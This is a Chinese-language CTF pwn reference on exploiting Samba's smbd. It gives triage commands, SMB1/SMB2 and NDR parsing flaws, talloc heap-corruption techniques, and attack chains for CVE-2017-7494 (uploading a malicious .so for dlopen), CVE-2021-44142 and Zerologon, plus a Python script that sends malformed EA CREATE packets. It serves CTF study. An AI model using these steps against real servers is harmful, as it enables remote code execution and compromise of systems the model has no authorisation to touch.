---
title: "CTF Pwn - Samba 堆溢出与协议栈利用"
categories: ["pwn"]
topics:
  - "SMB1/SMB2 报文结构与长度字段"
  - "Samba talloc 堆布局与请求尺寸控制"
  - "DCE/RPC NDR 解析的整数溢出模式"
  - "CVE-2017-7494 is_known_pipename 与模块加载"
  - "CVE-2021-44142 vfs_fruit 越界解析"
  - "smbd 调试、补丁 diff 定位与版本判定"
signals:
  - "445/tcp 或 139/tcp 开放且 smb-os-discovery 回显 Samba"
  - "SMB2 报文头前四字节为 fe 53 4d 42（\\xfeSMB）"
  - "NetBIOS 会话头首字节 0x00 后随 ff 53 4d 42"
  - "smbclient -L 输出的 Server/Native OS 字段含 Samba 4.x"
  - "题目附带 vfs_fruit.so、smbd patch diff 或 source4/librpc 片段"
  - "rpcclient 可匿名打开 samr/netlogon/lsrpc 管道"
  - "共享目录可写（smbclient put 成功）且仍接受 NT1 dialect"
load_when: "目标开放 139/445、给出 Samba 版本或 smbd 补丁、需要在 SMB1 模块加载 / SMB2 EA 解析 / DCERPC NDR 三条路线间取舍时加载本文"
---

# CTF Pwn - Samba 堆溢出与协议栈利用

> **适用版本**：Samba 3.5–4.15 各分支（4.4/4.5/4.6/4.13/4.14/4.15 补丁号互不通用）；glibc 侧只影响底层 malloc 行为，talloc 布局与版本无关
> **最后更新**：2026-12-13
> **覆盖**：SMB1/SMB2 报文长度字段、talloc 堆布局控制、NDR 整数问题、is_known_pipename 模块加载、vfs_fruit 越界、版本对齐与补丁 diff 反查
> **参考**：Samba 官方安全公告、MS-SMB2 规范、Samba wiki、impacket 项目、NVD
> 

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

- **看到 445 开放且 `nmap -p445 --script smb-os-discovery` 回显 `Samba 4.x.y`**：说明对端是 Samba 而非 Windows SMB，所有 CVE 判据必须对齐 Samba 的版本线（4.4/4.5/4.6/4.13/4.14/4.15 的修复补丁号各不相同，同一个小版本号在两条分支上含义不同）。
- **看到 SMB2 头前四字节 `fe 53 4d 42`（`\xfeSMB`）**：说明走 SMB2/3，SMB1 专属漏洞（`is_known_pipename`、NT Trans 长度字段错配）默认不可达，必须先用 `-m NT1` 试探服务端是否仍允许降级。
- **看到 NetBIOS 会话头 `00` + 3 字节长度，紧随 `ff 53 4d 42`**：说明是 139 端口上的 SMB1 over NetBIOS，报文总长由 NetBIOS 头里 17 位长度字段决定，构造超长报文时这一层要先算对，否则 `smbd` 在读到 SMB header 前就断开。
- **看到 `SMB2 NEGOTIATE` 响应 `DialectRevision` 为 0x0210/0x0300/0x0311**：说明 `server min protocol` 已抬到 SMB2，SMB1 路线基本堵死，考点会落在 SMB2 的 CREATE EA 上下文或复合请求链上。
- **看到共享列表里存在可写共享且 `smbclient` 能 `put` 成功**：说明 CVE-2017-7494 的两个前提拿到一个（可写共享），剩下一半是 SMB1 可达性，两者同时成立即直接进入模块加载路线。
- **看到 `rpcclient -U '' -N` 能打开 `\samr`、`\netlogon`、`\lsarpc`**：说明 DCE/RPC over SMB 路径可达，攻击面从报文层转到 `ndr_pull_*` 解析器，题目若给 `source4/librpc` 的 diff 基本可以确认。
- **看到题目附带 `vfs_fruit.so`、`vfs_fruit.c` 或 `ad_unpack` 相关函数**：说明考点是 AppleDouble 扩展属性解析（CVE-2021-44142 型），入口在 SMB2 CREATE 的 EA 列表或 `fruit:metadata=stream` 的 xattr 名，而非通用 SMB 头。
- **看到 `smbd` 崩溃日志里 `SIGSEGV` 落在 `ndr_pull_*` / `ad_unpack` / `talloc_chunk`**：说明溢出点在 NDR 或 EA 解析，堆布局由 RPC 请求尺寸与字段顺序控制，可转入尺寸阶梯实验。
- **看到只有 139 且 `smb-vuln-ms17-010` 报 not vulnerable**：说明不是 EternalBlue，别在 MS17-010 上耗时间，直接转 Samba 版本线对照。
- **看到 `smbd -V` 或 `smbstatus --version` 能读出版本但 nmap 读不到**：说明 banner 被裁剪，版本可从 `SMB2 NEGOTIATE` 的 `ServerGuid`、`Native OS` 字符串、或 `/usr/sbin/smbd` 的 `.comment` 段残补。
- **看到 445 上 `SESSION_SETUP` 只回 NTLMSSP 而不回 Kerberos**：说明未接入 AD，认证走本地 `smbpasswd` 数据库，guest/匿名策略通常更宽松，可优先试空凭据枚举。
- **看到响应里 `SMB2_FLAGS_SIGNED` 恒为 1 且协商出 0x0311**：说明启用了 SMB3 签名/加密，畸形明文会在解密层被丢弃，注入点必须前移到 `NEGOTIATE` 或 `SESSION_SETUP`。

决策树（看到 X → 下一步）：

- **Samba < 4.6.5 且 SMB1 可达且存在可写共享** → 直奔 CVE-2017-7494：把 `.so` 上传到共享，再以 `\\host\share\mod.so` 形式请求触发 `dlopen`。
- **Samba 4.13.0–4.13.16 / 4.14.0–4.14.11 / 4.15.0–4.15.4 且配置里有 `vfs objects = fruit`** → 走 CVE-2021-44142，从 EA 名长度入手。
- **只暴露 RPC 管道、版本落在 3.5.0–4.1.16** → 先试 CVE-2015-0240（`_netr_ServerPasswordSet` 的未初始化指针 free），再考虑堆布局。
- **目标自称 AD DC 且 `netlogon` 可达** → 先打 Zerologon（CVE-2020-1472）的空凭据路线，成功则不需要堆利用。
- **完全拿不到版本串** → 用 `DialectRevision` + `Native OS` + 共享名默认值（`IPC$`、`print$` 是否存在）交叉推断，再决定分支。
- **有 patch diff 但无版本** → 从 diff 上下文的函数名 `git log -S '<函数名>'` 反查 Samba 源码 tag，版本自然浮现。
- **确认堆溢出但偏移不可控** → 用 `SMB2 WRITE` 长度、`ioctl` 输入缓冲、`QUERY_DIRECTORY` 的 `OutputBufferLength` 做尺寸阶梯，先量可控距离再谈利用。
- **抓到 SMB3 加密流量且无会话密钥** → 放弃报文层注入，转 `smbd` 本地配置、模块加载路径，或 135 端口上的 RPC over TCP。

按序补测清单（命中即止）：

1. `nmap -p139,445 -sV --script smb-os-discovery,smb2-security-mode <ip>`
2. `smbclient -L //<ip>/ -N -m NT1`（能否降级到 SMB1）
3. `smbmap -H <ip> -u '' -p ''`（匿名可写共享）
4. `rpcclient -U '' -N <ip> -c 'enumdomusers'`（RPC 可达性与匿名权限）
5. `nmap -p445 --script smb-vuln-cve-2017-7494 <ip>`（脚本命中即收敛）
6. `tshark -r cap.pcap -Y 'smb2.cmd == 5 || smb.cmd == 0x25' -V`（抓包里确认实际走的命令）

## 核心知识点

### SMB1 报文结构与长度字段

- NetBIOS 会话服务头 4 字节：`type(1) + length(3)`，`type` 为 `0x00` 表示会话消息，长度字段高 1 位是 flag，低 17 位是有效长度，`smbd` 用它来决定 `inbuf` 的分配大小。
- SMB1 头固定 32 字节：`ff 53 4d 42` + `command(1)` + `status(4)` + `flags(1)` + `flags2(2)` + 12 字节 PID/TID/UID/MID + 8 字节保留 + `WordCount(1)`。
- `WordCount` 后跟 `WordCount` 个 16 位小端字（Parameter），再跟 `ByteCount(2)` 与 `ByteCount` 字节数据；解析器按 word 里的 offset 从 data 区取指针，**offset 不做上界校验就是越界读的经典起点**。
- `SMB_COM_NT_TRANSACT`（0xA0）与 `SMB_COM_TRANSACTION2`（0x32）各带 `TotalParameterCount` / `TotalDataCount` / `ParameterCount` / `DataCount` 四个 16 位字段，分片重组时用 Total 预分配、用 Count 拷贝，两者不一致即产生分配/拷贝错配。
- `SMB_COM_NT_CREATE_ANDX`（0xA2）是文件打开入口，`NameLength` 是 16 位、名字在 data 区，长度超出实际数据即触发对 `req->buf` 的越界。
- `SMB_COM_SESSION_SETUP_ANDX`（0x73）承载 NTLMSSP blob，`SecurityBlobLength` 与实际 blob 长度不一致时进入 `ntlmssp` 解析器。
- `smbd` 侧对应结构是 `struct smb_request`：`wct` / `vwv` 指向 word 数组，`buflen` / `buf` 指向数据区，越界最终表现为这两个指针的偏移错乱。
- 修复范式：Samba 在 `smbd_smb1_*` 里加 `smb_buffer_oob()` 一类的边界宏，diff 里出现「新增 `if (offset + len > buflen) return false`」即说明该处曾是漏洞点。
- `SMB_COM_WRITE_ANDX`（0x2F）的 `DataOffset` 是 16 位、相对 SMB 头计数的偏移，与 `DataLength` 组合后若越过 `ByteCount` 声明区，`smbd` 按偏移直接读 `req->buf`，是最常见的「读越界」入口。
- 分片重组（secondary transaction）中，`smb_vwv` 的 `TotalParameterCount` 与已收字节数的比较发生在 `smbd_smb1_trans2` 收尾；先发大 Total 再发小 Count，可让缓冲区按 Total 分配、只填 Count 字节，留出未初始化区。

```text
NetBIOS:  00 <len:3>
SMB1 hdr: ff 53 4d 42 | cmd | status | flg | flg2 | pid/tid/uid/mid | rsvd | wc
params:   wc * (2 bytes)
data:     bc(2) | bc bytes      <- word 里的 offset 指向这里
```

### SMB2 报文结构与复合请求

- SMB2 头固定 64 字节：`fe 53 4d 42` + `StructureSize(2)=64` + `CreditCharge(2)` + `Status(4)` + `Command(2)` + `CreditRequest(2)` + `Flags(4)` + `NextCommand(4)` + `MessageId(8)` + `ProcessId(4)` + `TreeId(4)` + `SessionId(8)` + `Signature(16)`。
- `NextCommand` 位于头偏移 0x14，语义是「下一条命令相对本头起始的偏移」，必须 8 字节对齐；复合请求由它串成链，解析器累加长度时若信任该字段就产生越界。
- 常用命令号：NEGOTIATE `0x0000`、SESSION_SETUP `0x0001`、TREE_CONNECT `0x0003`、CREATE `0x0005`、CLOSE `0x0006`、READ `0x0008`、WRITE `0x0009`、IOCTL `0x000B`、QUERY_DIRECTORY `0x000E`、QUERY_INFO `0x0010`、SET_INFO `0x0011`。
- 各请求的 `StructureSize`：NEGOTIATE 36、SESSION_SETUP 25、TREE_CONNECT 9、CREATE 57、WRITE 49、READ 49、IOCTL 57、QUERY_INFO 41、SET_INFO 33；服务端会校验该字段，改小可让后续字段解读错位。
- `Flags &= SMB2_FLAGS_SIGNED (0x8)` 时才校验 `Signature`；未签名请求直接进业务逻辑，CTF 里签名校验常被简化掉。
- `CreditCharge = (payload_len - 1) / 65536 + 1`，服务端用它在 `smbXsrv_connection` 里预分配信用与缓冲，声明值与真实 payload 不符会影响后续分配尺寸。
- CREATE 的 `CreateContextsOffset/CreateContextsLength` 指向 EA 上下文链，`SMB2_CREATE_EA_BUFFER` 里的 `EaNameLength(1) + EaValueLength(2)` 是 AppleDouble 解析的入口（CVE-2021-44142 的落点）。
- SMB3 的 `SMB2_TRANSFORM_HEADER`（`fd 53 4d 42`）包裹加密负载，`OriginalMessageSize` 与 `Nonce` 在头里；CTF 若简化实现，往往只做明文。
- `SMB2 WRITE` 的 `DataOffset` 是 16 位（相对 SMB2 头），`Length` 是 32 位；`CreditCharge` 只影响信用与预分配，改小它不会改变实际拷贝长度，属常见「字段自洽」陷阱。
- `SESSION_SETUP` 在返回 `STATUS_MORE_PROCESSING_REQUIRED` 时会多次往返，每次可携带新的安全 blob；在第二次 blob 里塞超长 `TargetInfo`，可直接触发 NTLMSSP 解析越界。

```python
import struct
def smb2_hdr(cmd, mid=1, next_cmd=0, tree=0, sess=0, flags=0x1):
    return struct.pack('<4sHHIHHIIQIIQ16s',
        b'\xfeSMB', 64, 1, 0, cmd, 1, flags, next_cmd,
        mid, 0xFEFF, tree, sess, b'\x00'*16)
# 复合示例：NEGOTIATE 紧跟 TREE_CONNECT，next 指向 0x40+64 对齐处
```

### talloc 与 Samba 堆布局控制

- `talloc` 是应用层分配器，块头 `struct talloc_chunk` 含 `next` / `prev` / `parent` / `child` / `size` / `flags` / `name`，`name` 是源码字符串常量指针，泄漏它即泄漏 `.rodata` 基址。
- 底层仍走 `malloc`：请求尺寸小于 `mmap_threshold`（默认 128KB）落主堆，超过则 `mmap`；因此触发溢出前要把「这次分配落在哪个 arena」算清楚。
- SMB 路径上的对象链是 `smbXsrv_connection` → `smbXsrv_session` → `smbXsrv_tcon` → 每请求的 `smb_request`，父指针决定了 `talloc_free` 的回收顺序，溢出改 `parent` 可在 free 时得到任意写。
- 攻击者能控制的分配尺寸来源：`ByteCount`、`DataCount`、`OutputBufferLength`、`InDataLength`、EA 名字长度；同一请求里多个尺寸字段可组合出稳定的尺寸阶梯。
- `talloc_report_full()` 会打印整棵树（含 `name`），拿到一个受控指针后可用它做「合法指针验证」，这是 CTF 里判断是否存在 `name` 泄漏的最快手段。
- 溢出到相邻块时，目标优先级依次是：`size`（伪造大块做重叠）> `child`/`parent`（free 时任意写）> `name`（仅信息泄漏）；改 `next`/`prev` 更接近 glibc unsorted bin 思路，但 talloc 自己不解链，收益低。
- `talloc_pool` 只用于高频小对象（如 `smbXsrv_*`），池内块无独立 `malloc` 头，溢出到池边界才进入相邻 malloc 块。
- `talloc_asprintf` / `talloc_strdup` 的尺寸取自报文里的字符串长度（共享名、EA 名、文件名），先分配再拷贝，越界点在 `memcpy` 而非 `malloc`，用 ASan 时会报在 `talloc` 内部。
- `talloc_free` 沿 `parent` 链递归释放，篡改 `parent` 后一次 free 会把任意指针当成 talloc 块处理，表现为 `talloc: invalid chunk` 或直接跳到攻击者构造的地址。

### NDR 与 DCERPC 的整数问题

- `ndr_pull_*` 的基本模式是「先读 count，再按 count 拉数组」；`ndr_pull_array_size()` 得到的 uint32 若未与 `ndr->data_size - offset` 比较，就产生可控越界读。
- conformant-varying array 在线上是三段：`max_count(4) + offset(4) + actual_count(4)` 后跟元素；只校验 `actual_count` 而忽略 `max_count` 是最常见的补丁缺口。
- `ndr_pull_charset()` 的长度取自 `ndr->data_size`，字符串声明 `[string]` 但底层字节流可超长，越界后可读相邻堆内存并在响应里回显（info leak 的主要来源）。
- `ndr_pull_struct_blob()` 与 `ndr_pull_union_blob()` 的 `element_size` 由调用方给定，若与 `ndr->data_size` 不整除，尾部会残留未初始化数据，配合 `memcpy` 造成 uninit → 指针误用。
- 补丁范式：在 `librpc/ndr/ndr_*.c` 里新增 `if (count > ndr->data_size / sizeof(elem)) return NDR_ERR_ARRAY_SIZE;`，diff 中该行的位置就是缺陷函数。
- CVE-2015-0240 属于另一类：`_netr_ServerPasswordSet` 解析出的 `pwd` 指针在错误路径上未初始化就被 `free`，用可控堆内容替换该指针可拿到一次任意释放。
- RPC over SMB 的管道名决定解析器：`\netlogon` → `netlogon.idl`，`\samr` → `samr.idl`，`\lsarpc` → `lsa.idl`，`\srvsvc` → `srvsvc.idl`，先确认管道再读对应 `.idl` 的数组字段。
- 盲目打 NDR 通常无效：先在本地 `samba` 源码里定位 `ndr_pull_xxx`，确认 count 与 `data_size` 的校验缺失，再构造对端只会「读」而不「崩」的最小报文。
- `ndr_pull_union_arm` 的判别式（discriminant）若超出分支数，会落到默认分支按错误类型解析；构造越界判别式是「让解析器读错类型」的常用手法。
- `[unique]` 指针先拉 referent id 再拉内容，id 为 0 表示 NULL，非 0 时不校验是否重复；重复构造同一 referent 可让解析器对同一块内存二次写入。

### 版本线、CVE 模式与补丁反查

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 3.0.0–3.0.25rc3 | `username map script` 配置项存在 | CVE-2007-2447，用户名里注入 `;` 执行命令 |
| 3.5.0–4.1.16 | `netlogon` 管道可匿名访问 | CVE-2015-0240，构造 `ServerPasswordSet` 畸形 NDR |
| 3.5.0–4.6.4（4.5.x < 4.5.10、4.4.x < 4.4.14） | SMB1 可达 + 可写共享 | CVE-2017-7494，上传 `.so` 并以共享路径请求 |
| 4.8+ 作 AD DC 且未打 2020-09 补丁 | 445 可达、`netlogon` 匿名 | CVE-2020-1472（Zerologon） |
| 4.12.x（4.12.2 前） | LDAP 389 开放且可匿名 | CVE-2020-10700，AD DC LDAP UAF |
| 4.13.0–4.13.16 / 4.14.0–4.14.11 / 4.15.0–4.15.4 | `vfs objects = fruit` | CVE-2021-44142，EA 越界读写 |
| 4.13.x–4.15.x + `fruit:metadata=stream` | EA 元数据流解析路径 | 构造超长 EA 名/值，优先打流式分支 |
| 任意版本 + `smbd --foreground` | 崩溃可观测、进程不重启 | 在此环境做尺寸阶梯与偏移量测 |

- 补丁反查三步：`git log --oneline -- <file>` 找修复提交 → `git show <sha>` 看被加的边界判断 → `git describe --contains` 得到受影响 tag 区间。
- 无源码时用 `strings /usr/sbin/smbd | grep -i 'samba version'` 与包管理器版本交叉验证，再对照发行版 backport（Debian/Ubuntu 的补丁号与上游不同，判据以发行版公告为准）。
- `smb.conf` 里两个高价值开关：`server min protocol`（决定 SMB1 是否可达）、`vfs objects`（决定走哪个模块解析器），先读配置再选路线。

### 调试与可观测性

- 前台高日志：`smbd -i -d 10 --no-process-group` 或 `smbclient --option='log level = 10'`，`-d` 越大越能把 `ndr_pull` 的 count 与实际长度打进日志。
- 附件调试：`gdb -p $(pgrep -o smbd) -ex 'info sharedlibrary' -ex 'bt'`，崩溃点落在 `ndr_pull_*` 就确认 NDR 路线。
- ASan 构建（CTF 常给源码）：`CFLAGS="-fsanitize=address -g -O0" ./configure --enable-debug && make -j`，跑 `make test` 或直接喂报文，ASan 直接给越界距离。
- 抓包解析：`tshark -r cap.pcap -Y 'smb2' -T fields -e smb2.filename -e smb2.ea.name`，EA 名与长度字段一目了然。
- 判断是否真溢出：同一报文长度 ±8 字节重复发送，若崩溃点随之平移，说明踩到的是可控相邻块而非随机野指针。
- 客户端侧复现用 `smbclient --debuglevel=10`，日志会打印每个 `ndr_pull` 的 offset 与剩余长度，比在服务端插桩快。
- 确认「是否执行到目标函数」：`gdb -p <pid> -ex 'break ndr_pull_netr_ServerPasswordSet' -ex continue`，命中即说明报文结构正确，剩下只是字段取值问题。

## 攻击链与解题流程

### Step 1 版本与通道判定

**目的**：在三条路线（SMB1 模块加载 / SMB2 EA 解析 / DCERPC NDR）里排除两条，避免把时间花在不可达路径上。

**命令**：`nmap -p139,445 -sV --script smb-os-discovery,smb2-security-mode <ip> && smbclient -L //<ip>/ -N -m NT1`

**失败分支**：nmap 拿不到版本时改读 `SMB2 NEGOTIATE` 响应的 `Native OS`/`Native LanMan` 字段（`tshark -V` 可直接看到），仍无线索则用 `smbclient -L` 的 `Server=` 行与默认共享组合推断，最后才考虑 `smbd -V`/包版本。

### Step 2 前提验证（可写共享 / EA 支持 / 匿名 RPC）

**目的**：确认所选路线的第二个前提，避免 Step 3 白做布局。

**命令**：`smbmap -H <ip> -u '' -p '' ; smbclient //<ip>/<share> -N -m NT1 -c 'put /tmp/probe.txt probe.txt; ls' ; rpcclient -U '' -N <ip> -c 'enumdomusers'`

**失败分支**：共享可读不可写时改走 SMB2 EA 写入（`SET_INFO` 的 `SMB2_FILE_FULL_EA_INFORMATION`），匿名 RPC 被拒则用 guest/低权账号，两者都不行说明考点在纯解析层（只读畸形报文），转 Step 3 的纯 PoC 模式。

### Step 3 尺寸阶梯与可控性量测

**目的**：测出「报文里哪个长度字段 → 分配多大 → 溢出多远」，得到可控偏移。

**命令**：用 Step 5 的脚本按 `ByteCount = 0x100, 0x200, 0x400, 0x800, 0x1000` 递增发包，配合 `dmesg -w` 或 `smbd -d 10` 观察崩溃地址平移。

**失败分支**：目标直接断连无日志（多数 CTF 容器无 `dmesg`）时，改用「响应差异」判据：越界读会回显相邻内存，比较不同长度下回包尾部字节是否变化；若完全无回显，则改打 `talloc` 的 `name` 泄漏或 `STATUS_INVALID_PARAMETER` 早退点。

### Step 4 构造原语（模块加载 / 重叠块 / 任意写）

**目的**：把 Step 3 的可控溢出转成可执行原语，优先选择「不依赖精确堆地址」的一条。

**命令**：CVE-2017-7494 路线为 `smbclient //<ip>/<share> -N -m NT1 -c 'put evil.so msf.so'`，随后请求 `\\<ip>\<share>\msf.so`；堆溢出路线则把溢出距离对齐到 `talloc_chunk.size`，用重叠块改写 `name` 指针做泄漏。

**失败分支**：`dlopen` 被 `modules dir` 限制时改用相对路径或 `%` 变量展开（`put /tmp/x.so ../x.so`）；堆路线若 `size` 篡改后 `talloc` 校验失败（`talloc_chunk` 的 `next/prev` 自洽检查），退回只改 `child` 指针换 free 时机。

### Step 5 稳定性验证与收敛

**目的**：确认原语在重复连接下稳定（Samba 每连接 fork 子进程，ASLR 布局按连接重随机），并给出可复现的最小 PoC。

**命令**：`for i in $(seq 1 20); do python3 poc.py <ip> || echo FAIL; done`，成功判据为该连接内 `id`/文件落地稳定出现，或崩溃地址在固定偏移 ±0x10 内。

**失败分支**：单次成功多次失败说明依赖堆随机性 → 改为「先泄漏再溢出」两阶段；每次都失败但偏移稳定 → 检查 NetBIOS 长度与 `NextCommand` 对齐；完全不可复现 → 保留崩溃样本作为 DoS 证据，并记录版本线结论。

## 常见变体与绕过

- **SMB1 被禁用**：服务端 `server min protocol = SMB2`；判据是 `smbclient -m NT1` 直接 `protocol negotiation failed`，此时改走 SMB2 CREATE 的 EA 上下文（CVE-2021-44142 型）。
- **可写共享但禁止执行**：`smbd` 以 `noexec` 挂载或 `veto files` 拦截；判据是 `put` 成功而 `\\host\share\x.so` 返回 `STATUS_ACCESS_DENIED`，改把 `.so` 放到 `modules dir` 可写的相对路径。
- **模块路径被截断在第一个 `/`**：`is_known_pipename()` 只取 `\` 前一段；判据是请求名含 `../` 时仍尝试加载共享内同名文件，利用点变成「共享名即模块名」。
- **NDR count 被 clamp**：新版 `ndr_pull_array_size` 已加 `count > data_size` 校验；判据是超大 count 返回 `NDR_ERR_ARRAY_SIZE`，改打分片（多 fragment 的 `Total` 与单片 `Count` 错配）。
- **SMB2 复合链被拆解**：服务端逐条校验 `NextCommand` 对齐；判据是 `NextCommand` 非 8 对齐时整包被拒，改成把溢出字段塞进第一个命令的 `StructureSize` 与 `CreateContextsLength`。
- **EA 名字长度字段为 1 字节**：`EaNameLength` 上限 255；判据是长度 >255 时被截断而非溢出，溢出改由 `EaValueLength(2 字节)` 或 `NextEaOffset` 承担。
- **smbd 非 root 运行**：`user = nobody` 或无 `CAP_DAC_OVERRIDE`；判据是拿到执行后 `id` 仍是普通用户，路线从「getshell」改为「读共享内的 flag 文件」。
- **SMB3 加密/签名强制**：`server signing = mandatory`；判据是未签名请求返回 `STATUS_ACCESS_DENIED`，需先完成 NTLM 认证拿 session key，或在 `SESSION_SETUP` 前就注入畸形包。
- **目标只暴露 139 且 NetBIOS 层限长**：单包上限 17 位长度（约 128KB）；判据是超过即被 NetBIOS 层丢弃，改用多片 `NT_TRANSACT` 的 secondary 请求拼接。
- **SMB1 的 AndX 链**：`NT_CREATE_ANDX` 的 `AndXOffset` 指向下一条命令，偏移未校验时可让解析器跳到 data 区中间；判据是回包为 `STATUS_INVALID_PARAMETER` 而非直接断连。
- **`smbd` 以 `-F` 前台运行**：崩溃后进程不重启、堆状态保留；判据是 `ps` 里只有一个 `smbd`，此时可反复微调参数做稳定化。

## 工具与脚本模板

- `nmap -p139,445 -sV --script smb-os-discovery,smb2-security-mode,smb-vuln-cve-2017-7494 <ip>`：一次拿到版本、签名策略与已知 CVE 命中。
- `smbclient -L //<ip>/ -N -m NT1`：`-m NT1` 强制 SMB1，用来验证降级是否被接受，比 nmap 更直接。
- `smbclient //<ip>/<share> -N -c 'put local.so remote.so; ls'`：上传模块并确认落盘，`-c` 支持多命令串。
- `smbmap -H <ip> -u '' -p '' -r <share>`：递归列共享权限，输出里的 `READ, WRITE` 就是 CVE-2017-7494 的第二前提。
- `enum4linux-ng -A <ip>`：一次性拉共享、用户、策略、OS 信息，适合开局侦察。
- `rpcclient -U '' -N <ip> -c 'enumdomusers; lsaquery'`：验证 RPC 管道可达与匿名权限，`lsaquery` 可拿域 SID。
- `impacket-smbclient <ip>` / `impacket-psexec`：前者交互式走 SMB，后者在拿到凭据后直接执行命令。
- `tshark -r cap.pcap -Y 'smb2.cmd == 5' -T fields -e smb2.ea.name -e smb2.create.context.length`：从抓包定位 EA 字段实际值。
- `gdb -p $(pgrep -o smbd) -ex 'bt' -ex 'p talloc_total_size(NULL)'`：附件后看崩溃栈与 talloc 总量，判断是否已进入解析器。
- `CFLAGS="-fsanitize=address -g -O0" ./configure --enable-debug && make -j$(nproc)`：源码题必备，ASan 直接报越界距离与相邻对象。
- `git -C samba log -S 'ndr_pull_array_size' --oneline -- source4/librpc`：从函数名反查修复提交，快速定位版本区间。
- `smbstatus --version; smbd -V`：拿到精确补丁号（如 `4.15.4-Debian`），Debian 的 `-Debian` 后缀对应 backport，判据以发行版公告为准。
- `nxc smb <ip> -u '' -p '' --shares`（NetExec）：一次验证匿名共享、SMB 签名与 dialect，输出比 `smbmap` 更结构化。
- `smbclient //<ip>/<share> -N -m NT1 -c 'recurse ON; ls'`：递归列目录，快速定位可写上传点与目标 `.so` 落点。

```bash
# 本地复现与崩溃定位
smbd -i -d 10 --no-process-group --configfile=/tmp/smb.conf &
gdb -p $(pgrep -o smbd) -ex 'break ndr_pull_netr_ServerPasswordSet' -ex continue
# 源码题：ASan 构建，越界距离直接打印
CFLAGS="-fsanitize=address -g -O0" ./configure --enable-debug && make -j8
```

```python
#!/usr/bin/env python3
# 依赖：仅标准库。功能：SMB2 negotiate + 构造带 EA 的 CREATE，用于 CVE-2021-44142 型题目的字段实验
import socket, struct, sys

def nbss(payload):
    return b'\x00' + len(payload).to_bytes(3, 'big') + payload

def hdr(cmd, mid=1, nxt=0, flags=0x1):
    return struct.pack('<4sHHIHHIIQIIQ16s', b'\xfeSMB', 64, 1, 0,
                       cmd, 1, flags, nxt, mid, 0xFEFF, 0, 0, b'\x00'*16)

def negotiate(dialect=0x0210):
    body = struct.pack('<HHHHI', 36, dialect, 1, 0, 0) + b'\x00'*16
    return hdr(0) + body

def create_ea(name_len, value_len, path='x'):
    ctx = struct.pack('<HBBH', 0, name_len, value_len, 0) + b'A'*name_len + b'B'*value_len
    body = struct.pack('<HBBIQQIIIIIH', 57, 0, 0, 0, 0, 0x12019f, 0, 0,
                       0, 0, 0, len(ctx)) + ctx + path.encode() + b'\x00'
    return hdr(5) + body

if __name__ == '__main__':
    ip = sys.argv[1]
    s = socket.create_connection((ip, 445), 5)
    s.sendall(nbss(negotiate()))
    print(s.recv(4096)[4:8].hex())          # 期望 fe534d42
    s.sendall(nbss(create_ea(0xff, 0x400)))
    print(s.recv(4096).hex()[:160])
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `smbclient -m NT1` 直接失败 | 服务端 `server min protocol = SMB2`，SMB1 已关 | 放弃 is_known_pipename，转 SMB2 CREATE EA 或 RPC 路线 |
| 上传 `.so` 成功但无回连 | `dlopen` 路径被 `modules dir` 限制或共享 noexec | 用相对路径 `../x.so`，或改把模块写进可写模块目录 |
| 溢出后进程直接退出无 core | CTF 容器无 `core_pattern`、`smbd` 被 supervisor 立即拉起 | 改用回显差异判据，或用 `-i -d 10` 前台跑自建实例 |
| 崩溃地址每次不同 | 每连接 fork，ASLR 按进程重随机 | 先做 info leak（`talloc` name / NDR 越界读），再谈精确覆盖 |
| 明明版本对但 PoC 不触发 | 发行版 backport 已修，或 `smb.conf` 未启用对应 `vfs objects` | 以 `smbd -V` 后缀 + `/etc/samba/smb.conf` 的 `vfs objects` 为准 |
| `NextCommand` 改了却整包被拒 | 复合链要求 8 字节对齐且每环 `StructureSize` 自洽 | 用单条请求承载溢出字段，或先把 `NextCommand` 对齐到 0x40 边界 |
| NDR 报文一发改就断连 | NetBIOS 长度与实际 SMB 长度不一致，`smbd` 在读头阶段就丢包 | 先保证 NBSS 长度 = SMB 总长，再核对 `TotalParameterCount` |

验证判据（满足才算成立）：

- 验证：同一畸形报文在不同 `ByteCount` 下崩溃地址等差平移，才算「命中可控相邻块」。
- 验证：把溢出字段置零后进程不崩、置原值后必崩，才算「该字段确为触发点」。
- 验证：`dlopen` 路线下 `smbclient` 请求返回 `STATUS_ACCESS_DENIED` 但日志出现 `Module ... not found`，才算「路径已进入加载器」。
- 验证：`talloc_report_full` 输出里出现攻击者构造的 `name` 字符串，才算拿到信息泄漏原语。
- 验证：ASan 构建下报 `heap-buffer-overflow` 且 `WRITE of size N` 与构造长度一致，才算溢出方向与距离都对上。
- 验证：`smbd -d 10` 日志里出现 `ndr_pull_*` 的 offset 与 `data_size` 不匹配告警，才能把结论落在 NDR 解析层。

## 进阶方向

- 在 Samba 4.15 源码里自建 fuzz harness（`source4/librpc` 的 `ndr_pull` 入口），用 ASan + libFuzzer 复现 CVE-2021-44142，验证「EA 名长度 1 字节 + 值长度 2 字节」的组合上限。
- 研究 `smbd` 的多进程模型与 `talloc` 池的交互：每连接一个子进程时，堆喷成功率与单进程模型差多少，可用 20 次重复实验量化。
- 把 `is_known_pipename` 的路径截断逻辑单独抽出来做单测，验证不同 `modules dir` 配置下的可达路径集合，形成「配置 → 可达模块名」映射表。
- 对 SMB2 复合链做长度累加 fuzz：固定 3 条命令、随机化 `NextCommand` 与 `StructureSize`，看服务端在哪一种组合下先越界。
- 研究 SMB3 加密下的攻击面：`SMB2_TRANSFORM_HEADER` 的 `OriginalMessageSize` 与实际解密长度不一致时，`smbd` 的解密路径是否有独立漏洞。
- 把本文的尺寸阶梯脚本改造成「自动找偏移」：以崩溃返回码/回显长度为反馈，二分搜索可控距离，产出可复用的偏移表。
- 对比 `smbd` 的 `fork` 与 `--foreground` 两种进程模型下的堆喷成功率，量化「进程模型 → 布局稳定性」，为比赛环境挑最优触发方式。

## 参考来源

- Samba 官方安全公告索引，https://www.samba.org/samba/security/ （访问于 2026-12-13）
- Samba 官方源码仓库（GitLab），https://gitlab.com/samba-team/samba （访问于 2026-12-13）
- Microsoft Open Specifications，MS-SMB2：Server Message Block Protocol Versions 2 and 3，https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-smb2/ （访问于 2026-12-13）
- Samba Wiki 主页（配置项与版本说明），https://wiki.samba.org/index.php/Main_Page （访问于 2026-12-13）
